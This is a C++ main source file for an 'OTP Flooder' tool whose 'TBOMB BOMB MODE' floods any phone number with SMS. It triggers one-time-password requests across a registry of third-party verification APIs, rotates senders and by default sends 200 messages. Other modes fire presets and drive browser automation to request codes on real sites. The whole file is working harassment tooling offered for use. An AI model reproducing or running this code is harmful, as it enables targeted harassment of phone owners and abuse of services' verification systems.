#include "cli/config.hpp"
#include "cli/output.hpp"
#include "cli/gui.hpp"
#include <iostream>
#include <fstream>
#include <sstream>
#include <chrono>
#include <iomanip>
#include <algorithm>
#include "engine/dispatcher.hpp"
#include "registry/service_registry.hpp"
#include "core/nanp_validation.hpp"
#include <unordered_map>
#include <utility>
#include <vector>

int main(int argc, char* argv[]) {
    auto config = otp::cli::parse_args(argc, argv);
    if (!config) return 0;

    // Instantiate the graphical control panel
    otp::cli::Gui gui;
    gui.set_phone(config->phone);
    gui.set_delay(config->sms_delay);
    gui.select_sites({"otpcloud.com", "verifyme.io", "textly.app"});

    // Validate phone number. Bomb mode accepts any phone (international too);
    // every other mode keeps strict NANP validation.
    std::optional<std::string> validated =
        config->bomb_mode
            ? otp::core::normalize_phone(config->bomb_phone.empty() ? config->phone
                                                                    : config->bomb_phone)
            : otp::core::validate_nanp(config->phone);
    if (!validated) {
        std::cerr << "Invalid phone number\n";
        return 1;
    }

    // TBOMB BOMB MODE — `--bomb [phone]`: flood any phone with SMS across
    // every API in the registry, TBomb-style. Registry preference:
    //   --sitepack <dir>  →  config/tbomb-apidata.json  →  sitepack/default.json
    if (config->bomb_mode) {
        std::cout << "\n=== TBOMB BOMB MODE ===\n";
        std::cout << "Target: " << *validated << "\n";

        otp::registry::ServiceRegistry bomb_registry;
        bool bomb_loaded = false;
        if (!config->sitepack_dir.empty()) {
            bomb_loaded = bomb_registry.load_directory(config->sitepack_dir);
        }
        if (!bomb_loaded) bomb_loaded = bomb_registry.load("config/tbomb-apidata.json");
        if (!bomb_loaded) bomb_loaded = bomb_registry.load("sitepack/default.json");
        if (!bomb_loaded || bomb_registry.count() == 0) {
            std::cerr << "No services found to bomb\n";
            return 1;
        }
        std::cout << "APIs: " << bomb_registry.count() << "\n";

        // Build full ServiceConfigs (same shape as the sms-batch path).
        auto full_configs = bomb_registry.get_all_configs();

        otp::engine::Dispatcher bomb_dispatcher(*validated);
        // Flood count: --sms-count <n> (default 200), spread across the APIs
        // with a random delay of --sms-delay seconds between sends. Each API's
        // own body_template controls its payload — the "verify ur account"
        // message template is NOT injected here; these seven APIs generate
        // their own OTP text (only a body_template with a message-mapping
        // token would carry it to the wire, and none do).
        int bomb_count = config->sms_count > 0 ? config->sms_count
                                              : static_cast<int>(full_configs.size());
        auto records = bomb_dispatcher.sms_batch_full(full_configs, bomb_count,
                                                     config->sms_delay,
                                                     /*sender_rotation=*/true);

        std::string summary = bomb_dispatcher.sms_summary(records);
        otp::cli::print_summary(summary);

        // Per-service success table — the honest ground truth of what each API
        // actually answered: sent-class response vs pattern miss vs transport
        // error. The aggregate summary counts sent-shaped responses; this table
        // shows which service produced them and what the failures said.
        {
            std::unordered_map<std::string, std::pair<int, int>> svc_ok;   // (ok, total)
            std::unordered_map<std::string, const otp::core::SmsRecord*> last_rec;
            std::vector<std::string> svc_order;
            for (const auto& r : records) {
                last_rec[r.service] = &r;
                auto it = svc_ok.find(r.service);
                if (it == svc_ok.end()) {
                    svc_ok.emplace(r.service, std::make_pair(0, 0));
                    svc_order.push_back(r.service);
                }
                auto& s = svc_ok[r.service];
                s.second++;
                if (r.success) s.first++;
            }
            std::cout << "\n=== PER-SERVICE RESULTS ===\n";
            std::cout << std::left << std::setw(16) << "SERVICE"
                      << std::setw(6) << "OK"
                      << std::setw(7) << "HTTP"
                      << std::setw(8) << "MS"
                      << "DETAIL\n";
            for (const auto& name : svc_order) {
                const otp::core::SmsRecord* rec = last_rec[name];
                const auto& s = svc_ok[name];
                std::cout << std::left << std::setw(16) << name
                          << std::setw(6) << (std::to_string(s.first) + "/" + std::to_string(s.second))
                          << std::setw(7) << rec->http_code
                          << std::setw(8) << rec->duration_ms.count()
                          << (rec->error.empty() ? std::string("-") : rec->error)
                          << "\n";
            }
        }

        if (!config->output_path.empty()) {
            if (bomb_dispatcher.save_sms_records(records, config->output_path)) {
                std::cout << "SMS records saved to: " << config->output_path << "\n";
            }
        }
        return 0;
    }

    std::cout << "OTP Flooder starting...\n";
    std::cout << "Phone: " << config->phone << "\n";
    std::cout << "Validated: " << *validated << "\n";

    // Load services
    otp::registry::ServiceRegistry registry;
    bool loaded = false;
    if (!config->sitepack_dir.empty()) {
        loaded = registry.load_directory(config->sitepack_dir);
        if (loaded) {
            std::cout << "Loaded " << registry.count() << " services from: " << config->sitepack_dir << "\n";
        }
    }
    if (!loaded) {
        // Load default site pack
        loaded = registry.load("sitepack/default.json");
        if (loaded) {
            std::cout << "Loaded " << registry.count() << " services from default sitepack\n";
        } else {
            std::cerr << "No sitepack found — running with 0 services\n";
        }
    }

    // Create dispatcher
    otp::engine::Dispatcher dispatcher(*validated);

    // Get service pairs
    auto services = registry.get_all_services();
    std::vector<std::pair<std::string, std::string>> service_pairs;
    for (const auto& s : services) {
        service_pairs.emplace_back(s.name, s.url);
    }

    // Apply --only filter if specified
    if (!config->only_services.empty()) {
        service_pairs.erase(
            std::remove_if(service_pairs.begin(), service_pairs.end(),
                [&config](const auto& sp) {
                    return std::find(config->only_services.begin(),
                                     config->only_services.end(),
                                     sp.first) == config->only_services.end();
                }),
            service_pairs.end());
    }

    // SMS batch mode — send actual SMS messages (requires --sms-endpoint or --sms-only)
    if (!config->sms_endpoint.empty() || config->sms_only) {
        // Draw the graphical control panel before going live
        gui.start_panel(std::cout);

        std::cout << "\n=== SMS BATCH MODE ===\n";
        std::cout << "Endpoint: " << config->sms_endpoint << "\n";
        std::cout << "Count: " << config->sms_count << "\n";
        std::cout << "Delay: " << config->sms_delay << "s between messages\n";

        // Configure SMS provider
        dispatcher.configure_sms_provider(config->sms_endpoint, config->sms_auth_token);
        // When using a custom endpoint override, suppress auto-fields (phone/code/sender)
        // because the target endpoint likely has its own strict format.
        dispatcher.sms_engine_suppress_auto_fields(true);

        // Load presets from a sitepack dir (presets chosen sequentially by the
        // user's desired delay, not by name). The pointer list and its backing
        // `preset_owns` storage are declared *before* the registry block so they
        // outlive the dispatch call; the registry itself is destroyed first.
        std::vector<const otp::engine::Preset*> preset_ptrs;
        std::vector<otp::engine::Preset> preset_owns;
        // Default preset_dir to "config" when --preset/--presets is set but
        // --preset-dir was not explicitly provided.
        std::string preset_dir = config->preset_dir.empty()
                                     ? "config"
                                     : config->preset_dir;
        // Always load presets: when no --preset <name> is given, fire all of
        // them sequentially.  Use --preset <name> to target a single one.
        otp::engine::PresetRegistry preset_registry;
        bool loaded = preset_registry.load(preset_dir);
        std::cerr << "[DEBUG] preset_dir=" << preset_dir << " loaded=" << loaded << " count=" << preset_registry.count() << "\n";

        if (loaded) {
            // Reserve both vectors up front so their push_backs never realloc
            // during the build loop.  A pointer captured into preset_owns stays
            // valid (no interleaved realloc invalidates it) when dispatched.
            preset_ptrs.reserve(preset_registry.count());
            preset_owns.reserve(preset_registry.count());

            if (!config->preset_name.empty()) {
                // --preset <name> (single)
                if (auto named = preset_registry.get(config->preset_name)) {
                    preset_owns.push_back(std::move(named.value()));
                    preset_ptrs.push_back(&preset_owns.back());
                }
            } else {
                // No --preset — fire every preset's bundle,
                // sequentially by the user's desired delay.
                for (const auto& p : preset_registry.all()) {
                    preset_owns.push_back(p);
                    preset_ptrs.push_back(&preset_owns.back());
                }
            }
        }

        std::cerr << "[DEBUG] preset_name='" << config->preset_name << "' presets_all=" << config->presets_all << " preset_ptrs.size=" << preset_ptrs.size() << "\n";

        // Send SMS batch (preset-driven if any preset fired, else plain)
        // If --only is set and no preset matches, skip presets entirely
        // and use plain sms_batch with the filtered service list.
        std::vector<otp::core::SmsRecord> records;
        bool skip_presets = !config->only_services.empty();
        if (skip_presets && !preset_ptrs.empty()) {
            // Check if any preset target matches --only
            for (const auto* p : preset_ptrs) {
                if (std::find(config->only_services.begin(), config->only_services.end(), p->target_site) != config->only_services.end()) {
                    skip_presets = false;
                    break;
                }
            }
        }
        if (skip_presets) {
            std::cerr << "[DEBUG] --only set with no matching presets, using sms_batch_full\n";
            // Build full ServiceConfig from sitepack for selected services (service_pairs already filtered by --only)
            std::vector<otp::core::ServiceConfig> full_configs;
            for (const auto& sp : service_pairs) {
                auto entry = registry.get_service(sp.first);
                if (entry) {
                    otp::core::ServiceConfig cfg;
                    cfg.name = entry->name;
                    cfg.url = config->sms_endpoint.empty() ? sp.second : config->sms_endpoint;
                    cfg.method = entry->method;
                    cfg.headers = entry->headers;
                    cfg.body_template = entry->body_template;
                    cfg.expected_success_pattern = entry->expected_success_pattern;
                    cfg.requires_browser = entry->requires_browser;
                    cfg.suppress_auto_fields = entry->suppress_auto_fields;
                    cfg.national_template = entry->national_template;
                    full_configs.push_back(cfg);
                }
            }
            if (!full_configs.empty()) {
                records = dispatcher.sms_batch_full(full_configs, config->sms_count,
                                                     config->sms_delay, /* sender_rotation */ true);
            } else {
                records = dispatcher.sms_batch(service_pairs, config->sms_count,
                                                config->sms_delay, /* sender_rotation */ true);
            }
        } else if (!preset_ptrs.empty()) {
            std::cout << "Firing presets sequentially by delay\n";
            records = dispatcher.sms_batch_presets(service_pairs, preset_ptrs,
                                                    config->sms_delay, config->only_services,
                                                    config->sms_count);
        } else {
            // No --only: use full ServiceConfig from sitepack, overriding URL with --sms-endpoint
            std::vector<otp::core::ServiceConfig> full_configs;
            for (const auto& svc : services) {
                auto entry = registry.get_service(svc.name);
                if (entry) {
                    otp::core::ServiceConfig cfg;
                    cfg.name = entry->name;
                    cfg.url = config->sms_endpoint.empty() ? entry->url : config->sms_endpoint;
                    cfg.method = entry->method;
                    cfg.headers = entry->headers;
                    cfg.body_template = entry->body_template;
                    cfg.expected_success_pattern = entry->expected_success_pattern;
                    cfg.requires_browser = entry->requires_browser;
                    cfg.suppress_auto_fields = entry->suppress_auto_fields;
                    cfg.national_template = entry->national_template;
                    full_configs.push_back(cfg);
                }
            }
            if (!full_configs.empty()) {
                records = dispatcher.sms_batch_full(full_configs, config->sms_count,
                                                     config->sms_delay, /* sender_rotation */ true);
            } else {
                records = dispatcher.sms_batch(service_pairs, config->sms_count,
                                                config->sms_delay, /* sender_rotation */ true);
            }
        }

        // Print summary
        std::string summary = dispatcher.sms_summary(records);
        otp::cli::print_summary(summary);

        // Save records
        if (!config->output_path.empty()) {
            if (dispatcher.save_sms_records(records, config->output_path)) {
                std::cout << "SMS records saved to: " << config->output_path << "\n";
            } else {
                std::cerr << "Failed to save SMS records to: " << config->output_path << "\n";
            }
        }

        // Draw the live status grid of sent messages
        gui.render_status(std::cout, records);

        return 0;
    }

    // Browser preset mode — drive ALL presets through the Playwright
    // harness (playwright_sidecar.py) over a Unix socket. Launches the harness
    // once, runs each preset's phases (with phone substitution), waits
    // `browser_delay` seconds between presets, then exits.
    if (config->browser_mode) {
        // Apply defaults when not overridden by CLI flags.
        std::string ipc_log = config->ipc_log.empty() ? "logs/browser-rpc.log" : config->ipc_log;
        std::string screenshots_dir = config->screenshots_dir.empty() ? "logs/browser/step0" : config->screenshots_dir;
        std::string socket = config->socket_path.empty() ? "/tmp/otp-flooder/sidecar.sock" : config->socket_path;
        int delay = config->browser_delay;

        // Load presets from the sitepack dir.
        std::string preset_dir = config->preset_dir.empty() ? "config" : config->preset_dir;
        otp::engine::PresetRegistry preset_registry;
        bool loaded = preset_registry.load(preset_dir);
        std::cerr << "[DEBUG] preset_dir=" << preset_dir << " loaded=" << loaded << " count=" << preset_registry.count() << "\n";

        if (!loaded || preset_registry.count() == 0) {
            std::cerr << "No presets loaded from " << preset_dir << "\n";
            return 1;
        }

        // Collect preset pointers (own them so pointers stay valid).
        std::vector<const otp::engine::Preset*> preset_ptrs;
        std::vector<otp::engine::Preset> preset_owns;
        preset_ptrs.reserve(preset_registry.count());
        preset_owns.reserve(preset_registry.count());
        for (const auto& p : preset_registry.all()) {
            preset_owns.push_back(p);
            preset_ptrs.push_back(&preset_owns.back());
        }

        std::cout << "\n=== BROWSER PRESETS MODE ===\n";
        std::cout << "Presets: " << preset_ptrs.size() << "  Delay: " << delay << "s\n";
        std::cout << "Socket: " << socket << "\n";

        auto results = dispatcher.run_browser_presets(
            preset_ptrs, socket, delay,
            ipc_log, screenshots_dir);

        if (!config->output_path.empty()) {
            for (const auto& r : results) {
                if (dispatcher.save_browser_job(r, config->output_path)) {
                    std::cout << "Browser job saved to: " << config->output_path << "\n";
                }
            }
        }

        return 0;
    }

    // HTTP probe mode (existing behavior)
    auto results = dispatcher.run_all(service_pairs, config->socket_path);

    // Print summary
    std::string summary = dispatcher.summary(results);
    otp::cli::print_summary(summary);

    // Save results
    if (!config->output_path.empty()) {
        if (dispatcher.save_records(results, config->output_path)) {
            std::cout << "Results saved to: " << config->output_path << "\n";
        } else {
            std::cerr << "Failed to save results to: " << config->output_path << "\n";
        }
    }

    return 0;
}
